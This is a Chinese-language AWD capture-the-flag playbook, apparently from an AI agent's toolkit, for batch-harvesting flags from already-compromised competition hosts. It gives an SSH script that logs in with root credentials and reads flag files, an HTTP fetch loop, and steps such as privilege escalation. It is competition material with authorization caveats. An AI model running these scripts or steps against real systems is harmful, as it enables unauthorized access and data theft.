# AWD 批量 Flag 获取

## 适用特征

- AWD 已拿到目标权限，需要定时批量读 flag 并提交。
- 多靶机/多路径/多服务；需要去重、限速、失败重试。

## 前置检查

1. 确认 flag 路径/格式（题目/平台说明）。
2. 确认提交接口（`FLAG_SUBMIT_URL`）或本地 `flags.txt`。
3. 不要高频轰炸目标/平台；加间隔。
4. 只在授权靶场。

## 常见 flag 位置

```bash
/flag
/flag.txt
/root/flag
/home/*/flag*
/var/www/html/flag*
环境变量：env | grep -i flag
数据库：SELECT ...（按题目）
```

## Python 批量读取（SSH 示例）

```python
import paramiko
import time

HOSTS = [
    {"host": "10.0.0.11", "user": "root", "pwd": "password"},
]
PATHS = ["/flag", "/flag.txt", "/root/flag"]

for h in HOSTS:
    try:
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect(h["host"], username=h["user"], password=h["pwd"], timeout=8)
        for p in PATHS:
            _, out, _ = c.exec_command("cat %s 2>/dev/null" % p)
            data = out.read().decode("utf-8", "ignore").strip()
            if data:
                print(h["host"], p, data)
        c.close()
    except Exception as e:
        print(h["host"], "ERR", e)
    time.sleep(1)
```

## HTTP 批量读取

```python
import requests

urls = ["http://10.0.0.11/flag.txt", "http://10.0.0.12/flag"]
for u in urls:
    try:
        r = requests.get(u, timeout=5)
        if r.status_code == 200 and r.text.strip():
            print(u, r.text.strip()[:200])
    except Exception as e:
        print(u, "ERR", e)
```

## 去重与提交

- 本地维护 `seen` 集合/文件，避免重复提交。
- 提交前校验格式：`前缀{内容}`。
- 提交失败只记录，不阻塞；赛后人工兜底。
- `src/agent/tools.py` 的 `submit_flag` 已支持本地记录 + 可选 POST。

## 判据/分支

| 现象 | 下一步 |
|---|---|
| 读不到 flag | 查权限/路径/容器/环境变量 |
| 权限不足 | 提权/换用户/读数据库 |
| 提交失败 | 查接口格式/token/频率 |
| 重复 flag | 去重，避免浪费 |
| 目标掉线 | 重试/换目标 |

## 常见坑

- 高频请求触发告警/封 IP；加 sleep。
- flag 可能带空格/换行；strip 后校验。
- 多队共享 flag；不要提交别人的。
- 只读不写，避免破坏目标。

## 参考

- `src/agent/awd.py`：`extract_flags`
- `src/agent/tools.py`：`submit_flag`
- `src/assets/playbooks/awd/01-opening-defense.md`
